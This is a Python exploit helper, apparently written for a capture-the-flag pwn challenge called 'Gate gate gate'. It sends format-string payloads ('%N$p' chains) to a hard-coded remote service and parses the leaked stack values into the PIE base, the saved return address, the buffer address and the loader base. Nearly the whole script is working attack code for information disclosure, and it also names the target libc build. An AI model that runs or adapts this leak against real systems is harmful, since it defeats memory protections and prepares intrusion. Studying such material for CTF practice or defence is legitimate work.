#!/usr/bin/env python3
"""Gate gate gate - live leak / analysis tool.

Reproduces the recovered stack/variadic-argument map against the live service.
The challenge binary (chall.zip) was unavailable (Google Drive global download
quota), so password recovery/reversal is left to solve.py once the binary is on
disk.

Usage:
    python3 gather.py --host 34.87.191.188 --port 9004
"""
import argparse
import re
import socket
import time

TOKEN = re.compile(rb"0x[0-9a-f]+|\(nil\)")


def recv_all(sock, timeout=1.2, cap=1 << 20):
    time.sleep(0.12)
    out = b""
    sock.settimeout(timeout)
    try:
        while len(out) < cap:
            c = sock.recv(65536)
            if not c:
                break
            out += c
    except socket.timeout:
        pass
    except OSError:
        pass
    return out


def one(host, port, fmt: bytes, wait=0.9):
    """Send a raw gate-1 payload (bytes) and return the full response."""
    s = socket.create_connection((host, port), timeout=10)
    s.settimeout(6)
    time.sleep(0.4)
    try:
        s.recv(4096)
    except Exception:
        pass
    s.sendall(fmt)  # caller includes NUL if desired
    out = recv_all(s, wait)
    s.close()
    return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="34.87.191.188")
    ap.add_argument("--port", type=int, default=9004)
    args = ap.parse_args()

    print("[*] benign flow")
    o = one(args.host, args.port, b"Alice\x00")
    print(o[:200].decode("latin1", "replace"))

    print("\n[*] leak slots 1,3,5,14,15,16,17,21,23,30,47,55,69,79")
    slots = [1, 3, 5, 14, 15, 16, 17, 21, 23, 30, 47, 55, 69, 79]
    fmt = b"|".join(b"%" + str(n).encode() + b"$p" for n in slots) + b"\x00"
    o = one(args.host, args.port, fmt)
    body = o.split(b"Success")[0].rstrip(b"\n")
    vals = body.split(b"|")
    d = {}
    for n, v in zip(slots, vals):
        try:
            d[n] = int(v, 16)
        except ValueError:
            d[n] = None
        print(f"  slot {n:2d}: {v.decode('latin1', 'replace')}")

    if d.get(79):
        base = d[79] - 0x40
        print(f"\n[+] PIE base  = {base:#x}  (AT_PHDR slot79 - 0x40)")
        if d.get(17):
            print(f"[+] gate1 saved RIP = {d[17]:#x} -> main+{d[17]-base:#x}")
    if d.get(1):
        buf = d[1]
        print(f"[+] name buffer = {buf:#x}")
        for n in (14, 16):
            if d.get(n) and 0 < d[n] - buf < 0x400:
                print(f"    slot {n} -> buffer+{d[n]-buf:#x}")
    if d.get(69):
        print(f"[+] slot69 (ld.so base / ELF) = {d[69]:#x}")

    print("\n[!] Exact libc seen in FinalRound/PWN/*/dist/: "
          "Ubuntu GLIBC 2.35-0ubuntu3.13")
    print("[!] Password is a fixed custom-hash secret; requires the chall binary.")


if __name__ == "__main__":
    main()
